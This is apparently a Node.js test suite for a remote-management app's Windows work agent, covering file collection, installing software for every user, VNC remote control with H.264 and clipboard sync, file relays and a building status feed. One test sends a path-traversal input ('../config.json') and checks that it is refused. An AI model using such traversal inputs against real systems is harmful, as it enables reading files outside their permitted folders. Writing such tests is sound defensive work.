    const back = await waitFor(async () => (await s.req('GET', '/api/items', { headers: own })).json.items.find(i => i.from === pc.id && i.name === 'a.txt'), 15000);
    assert.equal((await s.req('GET', `/api/file/${back.id}`, { headers: own })).body, 'hello from the work PC');
    r = await files('/delete', { share, path: rel, names: ['notes2.txt', 'nope.txt'] });
    assert.equal(r.json.deleted, 1, r.body);
    // (1.52, the agent 1.5) A piece of a file; PC to PC: from the work PC into a folder on a Windows PC 1.40 the asker may
    // control (here the asking laptop itself, which answers the put)
    const piece = await s.req('GET', `/api/devices/${pc.id}/files/stream?share=${share}&path=${encodeURIComponent(rel)}&name=a.txt`, { headers: { ...own, Range: 'bytes=6-9' } });
    assert.deepEqual([piece.status, piece.body, piece.headers['content-range']], [206, 'from', 'bytes 6-9/22'], piece.body);
    const own140 = { ...own, 'X-Beam-App-Version': '1.40.0' };
    assert.equal((await s.req('PUT', '/api/devices/me/status', { headers: json(own140), body: JSON.stringify({ remoteControl: true, locked: false }) })).status, 204);
    const ownEv = await openEvents(s.port, own140);
    try {
      await ownEv.wait('hello');
      const sendR = await post(s, `/api/devices/${pc.id}/files/send`, { share, path: rel, names: ['a.txt'], to: { device: 'ownlaptop01', share: '00000043', path: 'Inbox' } }, own140);
      assert.deepEqual([sendR.status, sendR.json.sending], [200, 1], sendR.body);
      const putAsk = (await ownEv.wait('files-put', undefined, 15000)).data;
      assert.deepEqual([putAsk.share, putAsk.path, putAsk.by], ['00000043', 'Inbox', 'ownlaptop01']);
      const sentItem = await s.req('GET', `/api/items/${putAsk.items[0]}`, { headers: own });
      assert.deepEqual([sentItem.json.from, sentItem.json.put, sentItem.json.name], [pc.id, true, 'a.txt']);
      assert.equal((await s.req('GET', `/api/file/${putAsk.items[0]}`, { headers: own })).body, 'hello from the work PC');
      await s.req('POST', '/api/devices/me/files', { headers: json(own140), body: JSON.stringify({ id: putAsk.id, ok: true, saved: 1 }) });
      const told = (await ownEv.wait('files-sent', undefined, 5000)).data;
      assert.deepEqual([told.ok, told.from, told.name], [true, 'Security Desktop', 'a.txt']);
    } finally { ownEv.close(); }
    assert.equal(r.json.skipped.length, 1);
    assert.ok(!fs.existsSync(path.join(scratch, 'notes2.txt')));
    assert.equal((await post(s, '/api/devices/ownlaptop01/files/mkdir', { share, path: rel, name: 'x' }, own)).status, 409, 'not a work PC');
    // Updates: the agent's own entry (its signed build in dist), and its download.
    fs.mkdirSync(s.dist, { recursive: true });
    for (const f of ['BeamWork.exe', 'BeamWork.exe.json']) fs.copyFileSync(path.join(ROOT, 'dist', f), path.join(s.dist, f));
    r = await s.req('GET', '/api/updates', { headers: own });
    assert.equal(r.json.work?.url, '/download/work');
    assert.match(r.json.work.sig, /^[A-Za-z0-9+/]{86}==$/);
    r = await s.req('GET', '/download/work', { headers: own, raw: true });
    assert.equal(r.status, 200);
    assert.equal(r.body.length, fs.statSync(exe).size);
    // (1.46.1) and for a new work PC without a sign-in, as Beam for Linux's app is
    r = await s.req('GET', '/install/work/BeamWork.exe', { raw: true });
    assert.equal(r.status, 200);
    assert.equal(r.body.length, fs.statSync(exe).size);
    assert.match(s.out, /is downloading the work agent \d+\.\d+\.\d+ to install it/);
    assert.ok(!s.out.includes(key));
  } finally {
    if (agent) agent.kill();
    await s.stop();
    await ts.close();
  }
});

test('1.50 the work agent 1.4 (console + test mode): collect answered as SYSTEM would (system, folders, a file filtered, events, processes; never outside a folder); an app installed for every user and uninstalled; its sessions in its status, a session that isn’t active refused; H.264 for a whole screen and the clipboard both ways (UTF-8) through the relay; an older agent told again about its update', async () => {
  const exe = path.join(ROOT, 'work-agent', 'bin', 'BeamWork.exe');
  if (!IS_WIN || !fs.existsSync(exe)) return console.log('    (skipped: BeamWork.exe isn’t built: work-agent\\build.cmd)');
  const LAP = '100.64.95.20';
  const ts = await fakeTailscale({
    self: ['100.64.95.100'],
    peers: [{ name: 'robin-laptop', ips: [LAP], user: 'robin@example.com' }],
    whois: { [LAP]: { login: 'robin@example.com', node: 'robin-laptop', ips: [LAP] } },
  });
  const s = await startServer('work-agent-150', 8793, { env: { BEAM_TAILSCALE: '', BEAM_TAILSCALE_SOCKET: ts.socket, BEAM_TAILSCALE_OWNERS: 'robin@example.com' } });
  const data = path.join(TMP, 'work-agent-150-data');
  const env = { ...process.env, BEAMWORK_DATA: data, BEAMWORK_TEST: '1' };
  let agent = null;
  try {
    const own = app(s.key, 'ownlaptop01', 'Robin Laptop', 'windows', { ...from(LAP), 'X-Beam-Profile': 'b2b2b2b2b2b2b2b2', 'X-Beam-App-Version': '1.38.0' });
    await s.req('GET', '/api/me', { headers: own });
    let r = await s.req('GET', '/api/info', { headers: own });
    for (const f of ['work-screens', 'work-collect', 'work-apps']) assert.ok(r.json.features.includes(f), f);
    // A newer agent in dist than the one that runs: told again once it reports (console: it only says so)
    fs.mkdirSync(s.dist, { recursive: true });
    fs.copyFileSync(exe, path.join(s.dist, 'BeamWork.exe'));
    fs.writeFileSync(path.join(s.dist, 'BeamWork.exe.json'), JSON.stringify({ version: '9.9.9', sha256: '0'.repeat(64), size: 1, sig: 'x' }));
    const key = (await post(s, '/api/work/enroll', { max: 1, anyMachine: true }, own)).json.key;
    const install = spawnSync(exe, ['install', '--server', `http://127.0.0.1:${s.port}`, '--key', key, '--name', 'Camera Server'], { env, encoding: 'utf8' });
    assert.equal(install.status, 0, install.stdout + install.stderr);
    agent = spawn(exe, ['console'], { env, stdio: ['ignore', 'pipe', 'pipe'] });
    let out = '';
    agent.stdout.on('data', d => { out += d; });
    agent.stderr.on('data', d => { out += d; });
    const list = async () => (await s.req('GET', '/api/devices', { headers: own })).json.devices;
    const pc = await waitFor(async () => (await list()).find(d => d.name === 'Camera Server' && d.status?.screens), 20000).catch(() => null);
    assert.ok(pc, `it reports its sessions: ${out}`);
    // 1. its sessions: this PC's console (the test's own account signed in at it)
    assert.ok(pc.status.screens.some(x => x.console && x.state === 'active'), JSON.stringify(pc.status.screens));
    await waitFor(() => /still runs the work agent 1\.\d+\.\d+: told again about 9\.9\.9/.test(s.out), 10000).catch(() => {});
    assert.match(s.out, /Camera Server still runs the work agent 1\.\d+\.\d+: told again about 9\.9\.9/);
    await waitFor(() => /Update: 9\.9\.9 is there/.test(out), 10000).catch(() => {});
    assert.match(out, /Update: 9\.9\.9 is there \(not installed while running in the console\)/);
    // 2. collect (read only)
    await waitFor(async () => (await list()).find(d => d.id === pc.id).can.collect, 10000);
    const collect = body => post(s, `/api/devices/${pc.id}/collect`, body, own);
    r = await collect({ what: 'system' });
    assert.equal(r.status, 200, r.body);
    assert.match(r.json.beam, /^work agent 1\.\d+\.\d+$/);
    assert.ok(r.json.memory.total > 0 && r.json.disks.length > 0 && r.json.tz.name, r.body);
    r = await collect({ what: 'folders' });
    assert.ok(r.json.folders.some(f => f.name === 'Beam work agent logs'), r.body);
    const drive = path.resolve(TMP).slice(0, 1).toUpperCase() + ':';
    assert.ok(r.json.folders.some(f => f.name === drive && f.drive), `the drives too: ${r.body}`);
    r = await collect({ what: 'file', folder: 'Beam work agent logs', path: 'agent.log', tail: 50 });
    assert.equal(r.status, 200, r.body);
    assert.match(r.json.text, /Signed in to Beam as a work PC/);
    const scratch = path.join(TMP, 'work-collect');
    fs.mkdirSync(scratch, { recursive: true });
    fs.writeFileSync(path.join(scratch, 'app.log'), 'one\ntwo: a problem\nthree\ntwo again\n');
    const rel = path.resolve(scratch).slice(3).split(path.sep).join('/');
    r = await collect({ what: 'file', folder: drive, path: `${rel}/app.log`, grep: '^two' });
    assert.equal(r.status, 200, r.body);
    assert.equal(r.json.text, 'two: a problem\ntwo again\n');
    assert.equal(r.json.matched, 2);
    r = await collect({ what: 'files', folder: drive, path: rel });
    assert.deepEqual(r.json.entries.map(e => e.name), ['app.log']);
    r = await collect({ what: 'file', folder: 'Beam work agent logs', path: '../config.json' });
    assert.equal(r.status, 409, 'never outside the folder');
    assert.equal(r.json.reason, 'bad');
    r = await collect({ what: 'events', log: 'Application', since: 43_200, level: 'all', max: 2 });
    assert.equal(r.status, 200, r.body);
    assert.ok(Array.isArray(r.json.events) && r.json.events.length <= 2);
    r = await collect({ what: 'processes', name: 'BeamWork' });
    assert.ok(r.json.processes.some(x => /BeamWork/i.test(x.name)), r.body);
    assert.equal(r.json.commandLines, false, 'flags only, never whole command lines');
    assert.match(s.out, /Robin Laptop collected system from Camera Server/);
    // 3. an app for every user: a program into Program Files (test mode: its own folder), then uninstalled
    r = await s.req('PUT', '/api/apps/file?name=WorkTool.exe&label=Work%20Tool', { headers: own, body: Buffer.from('MZ not really a program') });
    assert.equal(r.status, 201, r.body);
    const appId = r.json.app.id;
    await waitFor(async () => (await list()).find(d => d.id === pc.id).can.apps, 10000);
    r = await post(s, `/api/apps/${appId}/install`, { devices: [pc.id] }, own);
    assert.equal(r.status, 200, r.body);
    assert.deepEqual(r.json.asked, ['Camera Server']);
    const stateOf = async () => (await s.req('GET', '/api/apps', { headers: own })).json.apps.find(a => a.id === appId).on[pc.id];
    await waitFor(async () => (await stateOf())?.state === 'installed', 20000).catch(() => {});
    assert.equal((await stateOf())?.state, 'installed', `${JSON.stringify(await stateOf())} ${out}`);
    const placed = path.join(data, 'Programs', 'Work Tool', 'WorkTool.exe');
    assert.equal(fs.readFileSync(placed, 'utf8'), 'MZ not really a program');
    r = await post(s, `/api/apps/${appId}/uninstall`, { devices: [pc.id] }, own);
    assert.equal(r.status, 200, r.body);
    await waitFor(async () => !(await stateOf()), 20000).catch(() => {});
    assert.equal(await stateOf(), undefined, out);
    assert.ok(!fs.existsSync(path.dirname(placed)), 'its folder gone');
    assert.match(s.out, /Camera Server installed Work Tool/);
    // 4. a session that isn't active: refused before the PC is asked
    await waitFor(async () => (await list()).find(d => d.id === pc.id).can.remoteControl, 10000);
    assert.equal((await post(s, '/api/rc/sessions', { device: pc.id, kind: 'vnc', screen: 70000 }, own)).status, 400);
    r = await post(s, '/api/rc/sessions', { device: pc.id, kind: 'vnc', screen: 4242 }, own);
    assert.equal(r.status, 409, r.body);
    assert.equal(r.json.reason, 'no-session');
    assert.equal((await post(s, '/api/rc/sessions', { device: 'ownlaptop01', kind: 'vnc', screen: 1 }, own)).status, 400, 'a work PC’s only');
    // 5. its screen as H.264 (a viewer that decodes it), the clipboard both ways
    r = await post(s, '/api/rc/sessions', { device: pc.id, kind: 'vnc' }, own);
    assert.equal(r.status, 201, r.body);
    const v = await wsOpen(s.port, `/api/rc/sessions/${r.json.id}/vnc`, own);
    assert.equal(v.status, 101);
    let at = 0;
    const take = async n => { await waitFor(() => v.data.length >= at + n, 20000).catch(() => { throw new Error(`no RFB data; agent: ${out}`); }); const b = v.data.subarray(at, at + n); at += n; return b; };
    assert.equal((await take(12)).toString(), 'RFB 003.008\n');
    v.send(Buffer.from('RFB 003.008\n'));
    await take(2);
    v.send(Buffer.from([1]));
    await take(4);
    v.send(Buffer.from([1]));
    const init = await take(24);
    const w = init.readUInt16BE(0), h = init.readUInt16BE(2);
    await take(init.readUInt32BE(20));
    const EXT = 0xC0A1E5CE | 0;
    const encs = [50, 7, -239, -313, -312, EXT];
    const se = Buffer.alloc(4 + 4 * encs.length);
    se[0] = 2;
    se.writeUInt16BE(encs.length, 2);
    encs.forEach((e, i) => se.writeInt32BE(e, 4 + i * 4));
    v.send(se);
    const ask = Buffer.alloc(10);
    ask[0] = 3;
    ask.writeUInt16BE(w, 6);
    ask.writeUInt16BE(h, 8);
    v.send(ask);
    const msg = async () => {
      const t = (await take(1))[0];
      if (t === 150) return { t };
      if (t === 248) { const f = await take(8); return { t, flags: f.readUInt32BE(3), payload: await take(f[7]) }; }
      if (t === 3) { const hd = await take(7); const len = hd.readInt32BE(3); return { t, ext: len < 0, data: await take(Math.abs(len)) }; }
      assert.equal(t, 0, `a message the viewer knows (${t})`);
      const n = (await take(3)).readUInt16BE(1);
      const rects = [];
      for (let i = 0; i < n; i++) {
        const x = await take(12);
        const rc = { x: x.readUInt16BE(0), y: x.readUInt16BE(2), w: x.readUInt16BE(4), h: x.readUInt16BE(6), e: x.readInt32BE(8) };
        if (rc.e === -239) { await take(rc.w * rc.h * 4); await take(Math.ceil(rc.w / 8) * rc.h); }
        else if (rc.e === 50) { const hd = await take(8); rc.flags = hd.readUInt32BE(4); rc.video = await take(hd.readUInt32BE(0)); }
        else if (rc.e === 7) {
          assert.equal((await take(1))[0], 0x90);
          let c = (await take(1))[0], n2 = c & 0x7f;
          if (c & 0x80) { c = (await take(1))[0]; n2 |= (c & 0x7f) << 7; if (c & 0x80) n2 |= (await take(1))[0] << 14; }
          await take(n2);
        } else if (rc.e !== -223) assert.fail(`encoding ${rc.e}`);
        rects.push(rc);
      }
      return { t, rects };
    };
    const nals = b => { const types = new Set(); for (let i = 0; i + 3 < b.length; i++) if (b[i] === 0 && b[i + 1] === 0 && b[i + 2] === 1) types.add(b[i + 3] & 0x1f); return types; };
    let caps = null, frame = null;
    for (let i = 0; i < 6 && (!caps || !frame); i++) {
      const m = await msg();
      if (m.t === 3 && m.ext) caps = m;
      else if (m.t === 0 && m.rects.some(x => x.e === 50 || x.e === 7)) frame = m;
    }
    assert.ok(caps, 'the clipboard’s caps (Extended Clipboard)');
    const capFlags = caps.data.readUInt32BE(0);
    assert.ok((capFlags & 1) && (capFlags & (1 << 24)) && (capFlags & (1 << 27)) && (capFlags & (1 << 28)), capFlags.toString(16));
    const video = frame?.rects.find(x => x.e === 50);
    if (/no H\.264 here/.test(fs.readFileSync(path.join(data, 'logs', 'agent.log'), 'utf8'))) console.log('    (this PC has no H.264 encoder: JPEG)');
    else {
      assert.ok(video, `the whole screen as H.264: ${JSON.stringify(frame?.rects.map(x => x.e))}`);
      assert.deepEqual([video.x, video.y, video.w, video.h], [0, 0, w - (w & 1), h - (h & 1)]);
      assert.equal(video.flags, 1, 'a new stream: the viewer resets its decoder');
      if (process.env.BEAM_SAVE_H264) fs.writeFileSync(process.env.BEAM_SAVE_H264, video.video); // (to decode it in a real browser by hand)
      const types = nals(video.video);
      assert.ok(types.has(7) && types.has(8) && types.has(5), `SPS, PPS and an IDR picture: ${[...types]}`);
    }
    // The viewer pastes: notify -> the agent asks (request) -> provide (zlib: its size, UTF-8, a 0); test mode's
    // stand-in clipboard takes it, and its change comes back as the PC's own copy (provide).
    const cut = (flags, payload = Buffer.alloc(0)) => {
      const b = Buffer.alloc(8 + 4 + payload.length);
      b[0] = 6;
      b.writeInt32BE(-(4 + payload.length), 4);
      b.writeUInt32BE(flags >>> 0, 8);
      payload.copy(b, 12);
      v.send(b);
    };
    const TEXT = 'héllo ✓ from the viewer\nline two';
    cut((1 << 27) | 1);
    let req = null;
    for (let i = 0; i < 20 && !req; i++) { const m = await msg(); if (m.t === 3 && m.ext && (m.data.readUInt32BE(0) & (1 << 25))) req = m; else if (m.t === 248 && m.flags & 0x80000000) { const a2 = Buffer.alloc(13); a2[0] = 248; a2[8] = 4; m.payload.copy(a2, 9); v.send(a2); } }
    assert.ok(req, 'the agent asks for the text');
    const utf8 = Buffer.from(TEXT, 'utf8');
    const raw = Buffer.alloc(4 + utf8.length + 1);
    raw.writeUInt32BE(utf8.length + 1, 0);
    utf8.copy(raw, 4);
    cut((1 << 28) | 1, zlib.deflateSync(raw));
    let back = null;
    for (let i = 0; i < 30 && !back; i++) { const m = await msg(); if (m.t === 3 && m.ext && (m.data.readUInt32BE(0) & (1 << 28))) back = m; else if (m.t === 248 && m.flags & 0x80000000) { const a2 = Buffer.alloc(13); a2[0] = 248; a2[8] = 4; m.payload.copy(a2, 9); v.send(a2); } }
    assert.ok(back, 'the PC’s clipboard comes back');
    const inner = zlib.inflateSync(back.data.subarray(4));
    const size = inner.readUInt32BE(0);
    assert.equal(inner.subarray(4, 4 + size).toString('utf8').replace(/\0$/, ''), TEXT, 'the same text, UTF-8, the viewer’s line ends');
    v.close();
    r = await post(s, `/api/devices/${pc.id}/log`, {}, own);
    assert.match(r.json.text, /Screen helper: the picture through (the graphics card|GDI)/);
    console.log(`    (${r.json.text.split(/\r?\n/).filter(l => /Screen helper/.test(l)).map(l => l.slice(21)).join('; ')})`);
    assert.doesNotMatch(r.json.text, /héllo/, 'never the clipboard in the log');
  } finally {
    if (agent) agent.kill();
    await s.stop();
    await ts.close();
  }
});

test('1.52 files on every PC: a Windows PC 1.40 that allows remote control hears the asker’s Tailscale facts with its files requests (drives and writes decided there), its write and drives passed on; writes need 1.40 and remote control, items to it with put=1; ranges relayed (a piece: 206; a whole file piece by piece; html as text; the type from the name); PC to PC through a ticket (the item put there, files-sent, then gone; a folder unpacked; a ticket only for its PC); nothing of the names in the log', async () => {
  const t = await rcSetup('files152');
  const evs = [];
  try {
    const { s, laptop, status } = t;
    const pc = { ...t.pc, 'X-Beam-App-Version': '1.40.0' };
    const other = { ...t.other, 'X-Beam-App-Version': '1.40.0' };
    const dev = async id => (await s.req('GET', '/api/devices', { headers: laptop })).json.devices.find(d => d.id === id);
    const info = (await s.req('GET', '/api/info', { headers: laptop })).json;
    for (const f of ['pc-files', 'files-stream', 'files-send']) assert.ok(info.features.includes(f), f);
    assert.equal((await status(pc, { locked: false })).status, 204);
    assert.equal((await dev('rcdesk00001')).can.write, false, 'remote control off: no writes');
    assert.equal((await status(pc, { remoteControl: true })).status, 204);
    await status(other, { remoteControl: true, locked: false });
    const d = await dev('rcdesk00001');
    assert.deepEqual([d.can.write, d.can.stream], [true, true]);
    const pcEv = await openEvents(s.port, pc), otherEv = await openEvents(s.port, other), lapEv = await openEvents(s.port, laptop);
    evs.push(pcEv, otherEv, lapEv);
    for (const e of evs) await e.wait('hello');
    const seen = new Set();
    const next = async (ev, name) => { const e = await ev.wait(name, x => !seen.has(x.id)); seen.add(e.data.id); return e.data; };
    const answer = (h, body) => s.req('POST', '/api/devices/me/files', { headers: json(h), body: JSON.stringify(body) });
    const ask = (route, body) => s.req('POST', `/api/devices/rcdesk00001/files${route}`, { headers: json(laptop), body: JSON.stringify(body) });
    const piece = (id, size, body) => s.req('POST', `/api/devices/me/files/range?id=${id}`, { headers: { ...pc, 'X-Beam-Size': String(size), 'Content-Type': 'application/octet-stream' }, body });
    // 1. The asker's Tailscale facts with each request; the drives and write come back
    let pending = ask('', {});
    let q = await next(pcEv, 'files-request');
    assert.equal(q.by, 'rclaptop001');
    assert.equal(q.viewer?.ip4, RC_NET.laptop.ip4, JSON.stringify(q));
    await answer(pc, { id: q.id, ok: true, shares: [{ id: 'abcdef12', name: 'Downloads' }, { id: '00000043', name: 'Local Disk (C:)', drive: true }] });
    let r = await pending;
    assert.deepEqual(r.json.shares, [{ id: 'abcdef12', name: 'Downloads' }, { id: '00000043', name: 'Local Disk (C:)', drive: true }]);
    pending = ask('', { share: '00000043', path: 'Users' });
    q = await next(pcEv, 'files-request');
    await answer(pc, { id: q.id, ok: true, share: '00000043', name: 'C:', path: 'Users', entries: [{ n: 'a.txt', s: 3, m: 1 }], write: true });
    r = await pending;
    assert.deepEqual([r.json.write, r.json.entries.length], [true, 1]);
    // 2. Writes to a Windows PC: only items sent to it with put=1
    const upload = (h, query, body = 'hey') => s.req('PUT', `/api/file?${query}`, { headers: { ...h, 'Content-Type': 'application/octet-stream' }, body });
    let up = await upload(laptop, 'name=n.txt&to=rcdesk00001');
    assert.equal(up.json.put, undefined);
    r = await ask('/put', { share: '00000043', path: 'Users', items: [up.json.id] });
    assert.deepEqual([r.status, r.json.reason], [400, 'item']);
    up = await upload(laptop, 'name=n.txt&to=rcdesk00001&put=1');
    assert.equal(up.json.put, true);
    pending = ask('/put', { share: '00000043', path: 'Users', items: [up.json.id] });
    q = await next(pcEv, 'files-put');
    assert.ok(q.viewer, 'its Tailscale facts too');
    await answer(pc, { id: q.id, ok: true, saved: 1, skipped: [] });
    assert.equal((await pending).json.saved, 1);
    // 3. Ranges
    const stream = (n, h = laptop) => s.req('GET', `/api/devices/rcdesk00001/files/stream?share=00000043&path=Users&name=${encodeURIComponent(n)}`, { headers: h });
    pending = stream('clip.mp4', { ...laptop, Range: 'bytes=4-' });
    q = await next(pcEv, 'files-range');
    assert.deepEqual([q.name, q.start, q.length, Boolean(q.viewer)], ['clip.mp4', 4, 2 * 1024 * 1024, true]);
    assert.equal((await piece(q.id, 10, '456789')).status, 204);
    r = await pending;
    assert.deepEqual([r.status, r.headers['content-range'], r.headers['content-type'], r.body], [206, 'bytes 4-9/10', 'video/mp4', '456789']);
    assert.equal(r.headers['accept-ranges'], 'bytes');
    pending = stream('page.html');
    q = await next(pcEv, 'files-range');
    assert.equal(q.start, 0);
    await piece(q.id, 10, '<b>h');
    q = await next(pcEv, 'files-range');
    assert.equal(q.start, 4, 'the next piece from where the last ended');
    await piece(q.id, 10, 'i</b>!');
    r = await pending;
    assert.deepEqual([r.status, r.headers['content-type'], r.headers['x-content-type-options'], r.body], [200, 'text/plain', 'nosniff', '<b>hi</b>!']);
    assert.match(r.headers['content-security-policy'], /sandbox/);
    pending = stream('setup.exe', { ...laptop, Range: 'bytes=0-1' });
    q = await next(pcEv, 'files-range');
    assert.equal(q.length, 2);
    await piece(q.id, 5, 'MZ');
    r = await pending;
    assert.equal(r.headers['content-type'], 'application/octet-stream');
    assert.match(r.headers['content-disposition'], /^attachment/);
    assert.equal((await piece('0000000000000000', 1, 'x')).status, 404, 'no such ask');
    // 4. PC to PC: Desktop → Other PC
    pending = ask('/send', { share: '00000043', path: 'Users', names: ['a.txt', 'Photos'], to: { device: 'rcother0001', share: '00000044', path: 'In' } });
    q = await next(pcEv, 'files-copy');
    assert.equal(q.dest.device, 'rcother0001');
    const ticket = q.dest.ticket;
    await answer(pc, { id: q.id, ok: true, sending: 2, skipped: [] });
    r = await pending;
    assert.deepEqual([r.status, r.json.sending, r.json.ticket], [200, 2, ticket]);
    const stray = await upload(other, `name=x.txt&to=rcdesk00001&ticket=${ticket}`);
    assert.equal(stray.json.ticket, undefined, 'a ticket only for the PC it was given to, to its target');
    const sent = await upload(pc, `name=a.txt&to=rcother0001&ticket=${ticket}`, 'abc');
    assert.deepEqual([sent.status, sent.json.put, sent.json.ticket], [201, true, ticket]);
    q = await next(otherEv, 'files-put');
    assert.deepEqual([q.share, q.path, q.items, q.by, Boolean(q.viewer), q.unzip], ['00000044', 'In', [sent.json.id], 'rclaptop001', true, undefined]);
    await answer(other, { id: q.id, ok: true, saved: 1 });
    let told = (await lapEv.wait('files-sent', x => x.name === 'a.txt')).data;
    assert.deepEqual([told.ok, told.from, told.to], [true, 'Desktop', 'Other PC']);
    await waitFor(async () => (await s.req('GET', `/api/items/${sent.json.id}`, { headers: laptop })).status === 404, 3000);
    // a folder, through a resumable upload: unpacked there
    const u = await s.req('POST', '/api/uploads', { headers: json(pc), body: JSON.stringify({ name: 'Photos.zip', size: 3, to: ['rcother0001'], ticket, folder: true }) });
    assert.equal(u.status, 201, u.body);
    const upEv = (await otherEv.wait('upload', x => x.id === u.json.id)).data;
    assert.equal(upEv.put, true, 'the PC there doesn’t start saving it to Downloads');
    const chunk = await s.req('PUT', `/api/uploads/${u.json.id}?offset=0`, { headers: { ...pc, 'Content-Type': 'application/octet-stream' }, body: 'zip' });
    assert.equal(chunk.status, 201, chunk.body);
    q = await next(otherEv, 'files-put');
    assert.deepEqual(q.unzip, [u.json.id]);
    await answer(other, { id: q.id, ok: false, reason: 'error', error: 'no room there' });
    told = (await lapEv.wait('files-sent', x => x.name === 'Photos.zip')).data;
    assert.deepEqual([told.ok, told.why], [false, 'no room there']);
    // 5. An older Windows app: no writes, no ranges, no PC to PC from it
    await status({ ...other, 'X-Beam-App-Version': '1.39.0' }, { remoteControl: true });
    const o = await dev('rcother0001');
    assert.deepEqual([o.can.write, o.can.stream], [false, undefined]);
    r = await ask('/send', { share: '00000043', path: 'Users', names: ['a.txt'], to: { device: 'rcother0001', share: '00000044', path: 'In' } });
    assert.deepEqual([r.status, r.json.reason], [409, 'not-work']);
    const named = s.out.split('\n').filter(l => /clip\.mp4|page\.html/.test(l)); // (a file sent is logged as any send is)
    assert.deepEqual(named, [], 'no names of files read in pieces in the log');
  } finally {
    for (const e of evs) e.close();
    await t.stop();
  }
});

test('1.51 the Building row: a hub’s status feed connected only after one good read (a wrong key, a hub that doesn’t answer, a bad address refused, nothing kept); read while someone looks (cut to known fields, links only to the hub’s machine), the last status kept when it goes away; its key never sent back or logged; not for work PCs; removed', async () => {
  const KEY = `hubkey_${'k'.repeat(30)}`;
  let hits = 0;
  let answer = null;
  const hub = http.createServer((req, res) => {
    hits++;
    if (req.headers.authorization !== `Bearer ${KEY}`) { res.writeHead(401); res.end('no'); return; }
    res.writeHead(200, { 'Content-Type': 'application/json' });
    res.end(JSON.stringify(answer));
  });
  await new Promise(r => hub.listen(0, '127.0.0.1', r));
  const base = `http://127.0.0.1:${hub.address().port}`;
  const feed = `${base}/api/status`;
  answer = {
    hub: 'Main Hub', site: 'work', site_label: 'Work', generated_at: '2026-12-04T14:47:12+00:00', link: `${base}/`,
    overall: { state: 'amber', title: 'Needs a look', summary: '6 of 8 systems OK', extra: 'not kept' },
    counts: { attention: 1, acknowledged_or_snoozed: 2, digest: 3, notes: 4 },
    attention: [{ title: 'AHU-2 supply fan failed', detail: 'since 08:10', level: 'critical', link: `${base}/a/1`, at: '2026-12-04T13:10:00Z' }, 7],
    tiles: [
      { key: 'network', label: 'Network', state: 'green', word: 'OK', detail: '56 of 56 up', link: `${base}/network` },
      { key: 'cams', label: 'Cameras', state: 'red', word: 'Down', detail: 'x'.repeat(500), link: 'http://elsewhere.example/a' },
      { label: '', state: 'green' }, 'junk',
    ],
    addresses: ['192.0.2.7'],
  };
  const s = await startServer('building151', 8794);
  let events = null;
  try {
    const own = app(s.key, 'ownpc000151', 'Owner PC', 'windows', from('100.64.51.40'));
    assert.equal((await s.req('GET', '/api/me', { headers: own })).status, 200);
    assert.ok((await s.req('GET', '/api/info', { headers: own })).json.features.includes('building'));
    const get = async () => (await s.req('GET', '/api/building', { headers: own })).json;
    assert.deepEqual(await get(), { set: false });
    const put = body => s.req('PUT', '/api/building', { headers: json(own), body: JSON.stringify(body) });
    let r = await put({ url: feed, key: `wrongkey_${'w'.repeat(20)}` });
    assert.deepEqual([r.status, r.json.reason], [400, 'key'], r.body);
    r = await put({ url: 'http://127.0.0.1:9/api/status', key: KEY });
    assert.deepEqual([r.status, r.json.reason], [400, 'down'], r.body);
    assert.equal((await put({ url: 'ftp://hub/api/status', key: KEY })).status, 400);
    assert.equal((await put({ url: feed, key: 'has a space in it' })).status, 400);
    assert.equal((await put({ url: feed })).status, 400, 'a key is needed the first time');
    assert.deepEqual(await get(), { set: false }, 'nothing kept');
    events = await openEvents(s.port, own);
    await events.wait('hello');
    r = await put({ url: feed, key: KEY });
    assert.equal(r.status, 200, r.body);
    await events.wait('building');
    assert.equal(r.json.set, true);
    assert.match(r.json.key, /^[0-9a-f]{8}$/);
    assert.equal(r.json.by, 'Owner PC');
    assert.ok(!r.body.includes(KEY), 'the key never comes back');
    const st = r.json.status;
    assert.equal(st.hub, 'Main Hub');
    assert.equal(st.site, 'Work');
    assert.equal(st.at, Date.parse('2026-12-04T14:47:12Z'));
    assert.deepEqual(st.overall, { state: 'warn', title: 'Needs a look', summary: '6 of 8 systems OK' });
    assert.deepEqual(st.counts, { attention: 1, snoozed: 2, digest: 3, notes: 4 });
    assert.equal(st.tiles.length, 2, 'a tile without a label and junk dropped');
    assert.deepEqual(st.tiles[0], { key: 'network', label: 'Network', word: 'OK', detail: '56 of 56 up', state: 'ok', link: `${base}/network` });
    assert.deepEqual([st.tiles[1].state, st.tiles[1].link, st.tiles[1].detail.length], ['bad', null, 200], 'a link to another machine dropped, the detail cut');
    assert.equal(st.attention.length, 1);
    assert.deepEqual(st.attention[0], { title: 'AHU-2 supply fan failed', detail: 'since 08:10', where: null, state: 'bad', link: `${base}/a/1`, at: Date.parse('2026-12-04T13:10:00Z') });
    assert.ok(!r.body.includes('192.0.2.7') && !r.body.includes('not kept'), 'only known fields');
    // Read while someone looks: fresh for 0.4 s here, then read again
    const before = hits;
    await get();
    assert.equal(hits, before, 'fresh: not read again');
    await sleep(500);
    answer.overall.state = 'green';
    assert.equal((await get()).status.overall.state, 'ok');
    assert.equal(hits, before + 1);
    // A work PC never sees it
    const ek = (await post(s, '/api/work/enroll', { max: 1, anyMachine: true }, own)).json.key;
    const wh = { ...from('100.64.51.41'), 'X-Beam-Device-Id': 'workpc00151', 'X-Beam-Device': 'Front%20Desk', 'X-Beam-Platform': 'work', 'X-Beam-App-Version': '1.4.1' };
    const login = await s.req('POST', '/api/login', { headers: json(wh), body: JSON.stringify({ secret: ek, client: 'app', deviceId: 'workpc00151' }) });
    assert.equal(login.status, 200, login.body);
    assert.equal((await s.req('GET', '/api/building', { headers: { ...wh, Authorization: `Bearer ${login.json.key}` } })).status, 403);
    // The address changed, the key kept
    r = await put({ url: `${base}/api/status?v=2` });
    assert.equal(r.status, 200, r.body);
    assert.equal(r.json.url, `${base}/api/status?v=2`);
    // The hub goes away: the last status, with the reason
    hub.close();
    hub.closeAllConnections?.();
    await sleep(500);
    r = await s.req('GET', '/api/building', { headers: own });
    assert.equal(r.json.reason, 'down', r.body);
    assert.equal(r.json.status.overall.state, 'ok', 'the last status kept');
    // Removed
    assert.equal((await s.req('DELETE', '/api/building', { headers: own })).status, 204);
    assert.deepEqual(await get(), { set: false });
    await waitFor(() => /The Building row couldn’t read the hub: nothing answers on that port/.test(s.out), 3000);
    assert.match(s.out, /Owner PC connected the Building row to Main Hub/);
    assert.match(s.out, /Owner PC disconnected the Building row/);
    assert.ok(!s.out.includes(KEY), 'the key never in the log');
  } finally {
    events?.close();
    hub.close();
    await s.stop();
  }
});

